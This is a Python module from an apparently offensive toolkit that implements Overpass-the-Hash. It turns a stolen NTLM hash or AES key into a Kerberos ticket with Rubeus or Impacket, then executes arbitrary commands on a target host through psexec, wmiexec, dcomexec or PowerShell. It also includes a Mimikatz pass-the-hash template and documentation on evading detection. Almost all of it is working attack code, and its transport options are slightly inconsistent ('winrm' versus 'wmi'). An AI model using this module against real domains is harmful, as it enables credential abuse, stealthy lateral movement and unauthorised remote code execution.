"""
winxploit.modules.lateral.overpass_the_hash - Overpass-the-Hash (OPTH)
======================================================================

Implements the Overpass-the-Hash (also known as "pass-the-key") technique
which converts an NTLM hash into a valid Kerberos TGT by performing an
AS-REQ to the domain controller.  The resulting TGT is then used for
Kerberos-based lateral movement.

**Mechanism**: In a standard Pass-the-Hash attack, the NTLM hash is used
directly for NTLM authentication.  Overpass-the-Hash takes this a step
further by using the NTLM hash (which is the Kerberos RC4 key) to
request a TGT from the Key Distribution Center (KDC).  Once the TGT is
obtained, all subsequent authentication is pure Kerberos, which:

1. Appears as normal Kerberos traffic to defenders.
2. Avoids NTLM-specific detection rules.
3. Can access services that require Kerberos authentication.
4. Works with constrained delegation and other Kerberos-only features.

OPSEC considerations:
    - **LOW**: After the initial AS-REQ, all traffic is standard Kerberos.
    - The AS-REQ itself uses RC4 encryption (downgrade from AES),
      which may trigger detection in environments monitoring encryption
      type usage.
    - Subsequent Kerberos authentication is indistinguishable from normal.
    - No NTLM authentication events after TGT acquisition.

Prerequisites:
    - A valid NTLM hash for a domain user.
    - Domain controller accessible (port 88 for Kerberos).
    - Target host accessible via the selected transport.

MITRE ATT&CK:
    - T1550.002 (Use Alternate Authentication Material: Pass the Hash)
    - T1558 (Steal or Forge Kerberos Tickets)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_KERBEROS_PORT = 88
_TRANSPORT_CHOICES = ["smb", "winrm", "dcom"]

_TRANSPORT_PORTS = {
    "smb": 445,
    "winrm": 5985,
    "dcom": 135,
}

# Impacket getTGT command (requests TGT using NT hash as RC4 key)
_IMPACKET_GETTGT = (
    'python3 -m impacket.getTGT '
    '-hashes {lm_hash}:{nt_hash} '
    '{domain}/{username} -dc-ip {dc_ip}'
)

# Rubeus asktgt (Windows)
_RUBEUS_ASKTGT = (
    'Rubeus.exe asktgt /user:{username} /domain:{domain} '
    '/rc4:{nt_hash} /dc:{dc_ip} /ptt'
)

# Rubeus asktgt with AES256 key (preferred over RC4)
_RUBEUS_ASKTGT_AES = (
    'Rubeus.exe asktgt /user:{username} /domain:{domain} '
    '/aes256:{aes_key} /dc:{dc_ip} /ptt'
)

# Impacket getTGT with AES key
_IMPACKET_GETTGT_AES = (
    'python3 -m impacket.getTGT '
    '-aesKey {aes_key} '
    '{domain}/{username} -dc-ip {dc_ip}'
)

# Mimikatz overpass-the-hash
_MIMIKATZ_OPTH = (
    'sekurlsa::pth /user:{username} /domain:{domain} '
    '/ntlm:{nt_hash} /run:"{command}"'
)

# Impacket execution with Kerberos
_IMPACKET_KERBEROS_SMB = (
    'KRB5CCNAME="{ccache_file}" python3 -m impacket.psexec '
    '-k -no-pass {domain}/{username}@{target} "{command}"'
)

_IMPACKET_KERBEROS_WMI = (
    'KRB5CCNAME="{ccache_file}" python3 -m impacket.wmiexec '
    '-k -no-pass {domain}/{username}@{target} "{command}"'
)

_IMPACKET_KERBEROS_DCOM = (
    'KRB5CCNAME="{ccache_file}" python3 -m impacket.dcomexec '
    '-k -no-pass {domain}/{username}@{target} "{command}"'
)

# PowerShell with injected TGT
_PS_KERBEROS_CMD = (
    'powershell.exe -NoProfile -Command "'
    "Invoke-Command -ComputerName '{target}' "
    "-ScriptBlock {{ {command} }} -Authentication Kerberos"
    '"'
)


class OverpassTheHashModule(BaseModule):
    """Overpass-the-Hash: convert NTLM hash to Kerberos TGT for lateral movement.

    This module implements the Overpass-the-Hash technique:

    1. Parse and validate the NTLM hash.
    2. Request a TGT from the KDC using the hash as the RC4 key.
    3. Cache the TGT (ccache format or inject via Rubeus).
    4. Use the TGT for Kerberos-authenticated lateral movement.
    5. Execute the command on the target host.

    **Why Overpass-the-Hash over Pass-the-Hash?**
    - Standard PtH uses NTLM authentication, which is increasingly
      monitored and restricted in modern environments.
    - OPTH converts to Kerberos, which blends in with normal domain
      authentication and can bypass NTLM restrictions.
    - Required for accessing services that only accept Kerberos auth.
    """

    # -- Module metadata ----------------------------------------------------

    name = "lateral/overpass_the_hash"
    description = (
        "Overpass-the-Hash -- convert NTLM hash to Kerberos TGT for "
        "stealthy Kerberos-based lateral movement"
    )
    authors = [
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1550/002/",
        "https://attack.mitre.org/techniques/T1558/",
        "https://www.thehacker.recipes/ad/movement/kerberos/pth",
        "https://github.com/GhostPack/Rubeus",
    ]
    mitre_attack = ["T1550.002", "T1558"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "AS-REQ with RC4 encryption (may trigger encryption downgrade alert)",
        "TGT cached in memory or on disk (ccache file)",
        "Kerberos TGS-REQ to target service",
        "Transport-specific artifacts (varies by transport)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _lm_hash: str = ""
    _nt_hash: str = ""
    _ccache_file: str = ""

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Domain Controller IP address (for TGT request)",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="NTLM_HASH",
            description=(
                "NTLM hash in LM:NT or :NT format "
                "(NT hash is used as RC4 Kerberos key)"
            ),
            option_type=OptionType.STRING,
            required=False,
            default="",
        )
        self.register_option(
            name="AES_KEY",
            description=(
                "AES256 key for Kerberos authentication "
                "(preferred over RC4 — avoids encryption downgrade alerts)"
            ),
            option_type=OptionType.STRING,
            required=False,
            default="",
        )
        self.register_option(
            name="CCACHE_FILE",
            description=(
                "Output path for the ccache ticket file "
                "(default: /tmp/<username>.ccache)"
            ),
            option_type=OptionType.STRING,
            required=False,
            default="",
        )
        self.register_option(
            name="DOMAIN",
            description="Target AD domain / Kerberos realm",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TARGET_HOST",
            description="Target host for lateral movement (FQDN preferred)",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute on the target host",
            option_type=OptionType.STRING,
            required=True,
            default="whoami",
        )
        self.register_option(
            name="TRANSPORT",
            description="Transport protocol for lateral movement",
            option_type=OptionType.ENUM,
            required=True,
            default="smb",
            choices=_TRANSPORT_CHOICES,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Validate hash and test KDC and target accessibility.

        Probes:
        1. Validate NTLM hash format.
        2. Test Kerberos port (88) connectivity to the DC.
        3. Test transport port connectivity to the target host.
        """
        rhost = self.get_option("RHOST")
        ntlm_hash = self.get_option("NTLM_HASH") or ""
        aes_key = self.get_option("AES_KEY") or ""
        target_host = self.get_option("TARGET_HOST")
        transport = self.get_option("TRANSPORT")

        # Validate: need either NTLM hash or AES key
        if not ntlm_hash and not aes_key:
            return CheckResult.not_vulnerable(
                details="Either NTLM_HASH or AES_KEY must be provided"
            )

        # Validate hash format if provided
        if ntlm_hash and not self._parse_hash(ntlm_hash):
            return CheckResult.not_vulnerable(
                details=f"Invalid NTLM hash format: {ntlm_hash}"
            )

        try:
            # Step 1: KDC connectivity
            kdc_open = await self._check_port(session, rhost, _KERBEROS_PORT)
            if not kdc_open:
                return CheckResult.not_vulnerable(
                    details=(
                        f"Kerberos port {_KERBEROS_PORT} is not reachable "
                        f"on DC {rhost}"
                    )
                )

            # Step 2: Target connectivity
            target_port = _TRANSPORT_PORTS.get(transport, 445)
            target_open = await self._check_port(
                session, target_host, target_port
            )

            if not target_open:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.5,
                    details=(
                        f"KDC is accessible but target transport port "
                        f"{target_port} ({transport}) is not reachable "
                        f"on {target_host}"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.85,
                details=(
                    f"NTLM hash is valid, KDC ({rhost}:{_KERBEROS_PORT}) "
                    f"is accessible, target transport port {target_port} "
                    f"({transport}) is accessible on {target_host}"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute Overpass-the-Hash lateral movement.

        Execution flow:
        1. Parse and validate the NTLM hash.
        2. Request a TGT from the KDC using the NT hash.
        3. Cache the TGT for subsequent requests.
        4. Execute the command on the target host via Kerberos.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Overpass-the-Hash -- NTLM to Kerberos TGT")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        ntlm_hash = self.get_option("NTLM_HASH") or ""
        aes_key = self.get_option("AES_KEY") or ""
        domain = self.get_option("DOMAIN")
        target_host = self.get_option("TARGET_HOST")
        command = self.get_option("COMMAND")
        transport = self.get_option("TRANSPORT")
        ccache_opt = self.get_option("CCACHE_FILE") or ""

        if not ntlm_hash and not aes_key:
            return ModuleResult.failure(
                error="Either NTLM_HASH or AES_KEY must be provided"
            )

        if ntlm_hash and not self._parse_hash(ntlm_hash):
            return ModuleResult.failure(
                error=f"Invalid NTLM hash format: {ntlm_hash}"
            )

        # Sanitize user-supplied inputs
        try:
            command = sanitize_command_arg(command)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Input sanitization failed: {exc}"
            )

        use_aes = bool(aes_key and len(aes_key) == 64)

        try:
            # -- Step 1: Display configuration ---------------------------------
            output_lines.append(f"[*] Domain Controller: {rhost}")
            output_lines.append(f"[*] Username: {domain}\\{username}")
            if use_aes:
                output_lines.append(
                    f"[*] AES256 key: {aes_key[:8]}...{aes_key[-4:]}"
                )
                output_lines.append(
                    "[*] Using AES256 (preferred -- avoids RC4 downgrade alert)"
                )
            elif ntlm_hash:
                output_lines.append(
                    f"[*] Hash: {self._lm_hash[:8]}...:{self._nt_hash[:8]}..."
                )
            output_lines.append(f"[*] Target: {target_host}")
            output_lines.append(f"[*] Transport: {transport}")
            output_lines.append(f"[*] Command: {command}")
            output_lines.append("")

            # -- Step 2: Verify KDC connectivity --------------------------------
            output_lines.append(
                f"[*] Verifying KDC connectivity ({rhost}:{_KERBEROS_PORT}) ..."
            )

            kdc_open = await self._check_port(session, rhost, _KERBEROS_PORT)
            if not kdc_open:
                return ModuleResult.failure(
                    error=(
                        f"KDC not reachable at {rhost}:{_KERBEROS_PORT}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] KDC is accessible")
            output_lines.append("")

            # -- Step 3: Request TGT -------------------------------------------
            if use_aes:
                output_lines.append(
                    "[*] Requesting TGT using AES256 key ..."
                )
            else:
                output_lines.append(
                    "[*] Requesting TGT using NT hash as RC4 key ..."
                )

            tgt_result = await self._request_tgt(
                session, rhost, username, domain,
                self._lm_hash if ntlm_hash else "aad3b435b51404eeaad3b435b51404ee",
                self._nt_hash if ntlm_hash else "",
                aes_key=aes_key if use_aes else "",
                ccache_path=ccache_opt,
            )

            if not tgt_result["success"]:
                return ModuleResult.failure(
                    error=f"TGT request failed: {tgt_result['error']}",
                    output="\n".join(output_lines),
                )

            ccache_file = tgt_result.get("ccache_file", "")
            self._ccache_file = ccache_file

            output_lines.append("[+] TGT obtained successfully")
            if ccache_file:
                output_lines.append(f"[+] Cached at: {ccache_file}")

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=ccache_file or f"{username}@{domain}.ccache",
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "{ccache_file}"' if ccache_file else "",
                    description=(
                        f"Kerberos TGT for {domain}\\{username} obtained "
                        f"via Overpass-the-Hash"
                    ),
                )
            )
            output_lines.append("")

            # -- Step 4: Verify target connectivity ----------------------------
            target_port = _TRANSPORT_PORTS.get(transport, 445)
            output_lines.append(
                f"[*] Verifying target connectivity "
                f"({target_host}:{target_port}) ..."
            )

            target_open = await self._check_port(
                session, target_host, target_port
            )
            if not target_open:
                return ModuleResult.failure(
                    error=(
                        f"Target transport port {target_port} ({transport}) "
                        f"is not reachable on {target_host}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Target is accessible")
            output_lines.append("")

            # -- Step 5: Execute command via Kerberos --------------------------
            output_lines.append(
                f"[*] Executing command via {transport} with Kerberos ..."
            )

            exec_result = await self._execute_with_tgt(
                session, target_host, domain, username,
                ccache_file, transport, command,
            )

            if not exec_result["success"]:
                return ModuleResult.failure(
                    error=(
                        f"Kerberos execution failed: {exec_result['error']}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Command executed successfully")
            output_lines.append("")

            cmd_output = exec_result.get("output", "")
            if cmd_output:
                output_lines.append("[+] Command output:")
                output_lines.append("-" * 40)
                output_lines.append(cmd_output)
                output_lines.append("-" * 40)
            else:
                output_lines.append("[*] No output captured")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Overpass-the-Hash failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  Overpass-the-Hash COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "dc": rhost,
                "target": target_host,
                "domain": domain,
                "username": f"{domain}\\{username}",
                "transport": transport,
                "ccache_file": ccache_file,
                "command": command,
                "command_output": cmd_output if cmd_output else "",
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1550.002", "T1558"],
            next_recommended=[
                "lateral/pass_the_ticket",
                "harvest/kerberos/tgt_dump",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(
        self, session: Any, host: str, port: int
    ) -> bool:
        """Test TCP connectivity to host:port."""
        cmd = (
            f'powershell.exe -NoProfile -Command "'
            f"$t = New-Object Net.Sockets.TcpClient; "
            f"try {{ $t.Connect('{host}', {port}); "
            f"Write-Output 'OPEN'; $t.Close() }} "
            f"catch {{ Write-Output 'CLOSED' }}"
            f'"'
        )
        stdout, _, _ = await self._exec(session, cmd)
        return "OPEN" in stdout.upper()

    def _parse_hash(self, ntlm_hash: str) -> bool:
        """Parse NTLM hash and store LM/NT components.

        Returns:
            True if parsing succeeded.
        """
        if not ntlm_hash:
            return False

        if ":" in ntlm_hash:
            parts = ntlm_hash.split(":", 1)
            self._lm_hash = parts[0] or "aad3b435b51404eeaad3b435b51404ee"
            self._nt_hash = parts[1]
        else:
            self._lm_hash = "aad3b435b51404eeaad3b435b51404ee"
            self._nt_hash = ntlm_hash

        if len(self._nt_hash) != 32:
            return False

        try:
            int(self._nt_hash, 16)
        except ValueError:
            return False

        return True

    async def _check_tool_available(
        self, session: Any, tool_name: str
    ) -> bool:
        """Check if a command-line tool is available on the system."""
        try:
            cmd = (
                f"which {tool_name} 2>/dev/null || "
                f"which impacket-{tool_name} 2>/dev/null"
            )
            stdout, _, rc = await self._exec(session, cmd)
            return rc == 0 and bool(stdout.strip())
        except Exception:
            return False

    async def _request_tgt(
        self,
        session: Any,
        dc_ip: str,
        username: str,
        domain: str,
        lm_hash: str,
        nt_hash: str,
        aes_key: str = "",
        ccache_path: str = "",
    ) -> dict[str, Any]:
        """Request a TGT from the KDC using the NT hash or AES key.

        Tries Rubeus (Windows) first, then Impacket getTGT.

        Args:
            aes_key: Optional AES256 key (preferred over RC4/NT hash).
            ccache_path: Optional output path for ccache file.

        Returns:
            dict with ``success``, ``error``, ``ccache_file``.
        """
        # Determine ccache output path
        ccache_file = ccache_path or f"/tmp/{username}.ccache"

        # Try Rubeus on Windows (pre-flight check)
        try:
            rubeus_available = await self._exec(
                session, "where Rubeus.exe 2>nul"
            )
            if rubeus_available[2] == 0 and rubeus_available[0].strip():
                if aes_key:
                    rubeus_cmd = _RUBEUS_ASKTGT_AES.format(
                        username=username, domain=domain,
                        aes_key=aes_key, dc_ip=dc_ip,
                    )
                else:
                    rubeus_cmd = _RUBEUS_ASKTGT.format(
                        username=username, domain=domain,
                        nt_hash=nt_hash, dc_ip=dc_ip,
                    )

                stdout, stderr, rc = await self._exec(session, rubeus_cmd)

                if rc == 0 and "[+]" in stdout:
                    return {
                        "success": True,
                        "error": "",
                        "ccache_file": "",  # Rubeus injects directly with /ptt
                    }
        except Exception:
            pass

        # Try Impacket getTGT (pre-flight check)
        impacket_available = await self._check_tool_available(
            session, "getTGT.py"
        )
        if not impacket_available:
            return {
                "success": False,
                "error": (
                    "Neither Rubeus nor Impacket getTGT found. "
                    "Install Impacket ('pip install impacket') or "
                    "place Rubeus.exe in PATH."
                ),
                "ccache_file": "",
            }

        try:
            if aes_key:
                gettgt_cmd = _IMPACKET_GETTGT_AES.format(
                    aes_key=aes_key,
                    domain=domain, username=username,
                    dc_ip=dc_ip,
                )
            else:
                gettgt_cmd = _IMPACKET_GETTGT.format(
                    lm_hash=lm_hash, nt_hash=nt_hash,
                    domain=domain, username=username,
                    dc_ip=dc_ip,
                )

            stdout, stderr, rc = await self._exec(session, gettgt_cmd)

            if rc == 0:
                return {
                    "success": True,
                    "error": "",
                    "ccache_file": ccache_file,
                }

            error_msg = stderr.strip() or stdout.strip() or f"Exit code {rc}"
            return {"success": False, "error": error_msg, "ccache_file": ""}

        except Exception as exc:
            return {
                "success": False,
                "error": str(exc),
                "ccache_file": "",
            }

    async def _execute_with_tgt(
        self,
        session: Any,
        target: str,
        domain: str,
        username: str,
        ccache_file: str,
        transport: str,
        command: str,
    ) -> dict[str, Any]:
        """Execute a command using the cached TGT.

        Returns:
            dict with ``success``, ``error``, ``output``.
        """
        try:
            if ccache_file and transport == "smb":
                exec_cmd = _IMPACKET_KERBEROS_SMB.format(
                    ccache_file=ccache_file, domain=domain,
                    username=username, target=target, command=command,
                )
            elif ccache_file and transport == "wmi":
                exec_cmd = _IMPACKET_KERBEROS_WMI.format(
                    ccache_file=ccache_file, domain=domain,
                    username=username, target=target, command=command,
                )
            elif ccache_file and transport == "dcom":
                exec_cmd = _IMPACKET_KERBEROS_DCOM.format(
                    ccache_file=ccache_file, domain=domain,
                    username=username, target=target, command=command,
                )
            else:
                # Fallback to PowerShell with Kerberos auth
                exec_cmd = _PS_KERBEROS_CMD.format(
                    target=target, command=command,
                )

            stdout, stderr, rc = await self._exec(session, exec_cmd)

            if rc != 0:
                error_msg = stderr.strip() or stdout.strip() or f"Exit code {rc}"
                if stdout and len(stdout.strip()) > 10:
                    return {
                        "success": True,
                        "error": "",
                        "output": stdout.strip(),
                    }
                return {"success": False, "error": error_msg, "output": ""}

            return {
                "success": True,
                "error": "",
                "output": stdout.strip() if stdout else "",
            }

        except Exception as exc:
            return {"success": False, "error": str(exc), "output": ""}
